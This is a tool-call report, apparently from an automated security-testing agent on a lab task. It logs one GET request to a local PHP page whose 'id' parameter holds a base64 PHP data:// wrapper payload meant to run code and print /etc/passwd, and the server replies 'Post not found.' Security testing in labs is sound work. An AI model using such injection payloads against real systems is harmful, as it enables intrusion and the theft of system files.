# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: post_php_data_wrapper_test
- **Call ID**: 3ELjfL0cJU2sTN51qqRkoj9zqGN

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: id=data://text/plain;base64,PD9waHAgZWNobyBmaWxlX2dldF9jb250ZW50cygnL2V0Yy9wYXNzd2QnKTsgPz4=
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/post.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/post.php)
[info] request packet (285 bytes):
GET /post.php?id=data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD9waHAgZWNobyBmaWxlX2dldF9jb250ZW50cygnL2V0Yy9wYXNzd2QnKTsgPz4%3D HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 361ns, connect: 243.457µs, server: 1.731045ms, total: 2.336079ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:285] saved to /home/djx/yakit-projects/temp/http-request-1734913033.txt
[info] response packet [size:196] saved to /home/djx/yakit-projects/temp/http-response-1818328199.txt
[info] response packet (196 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 10:40:46 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
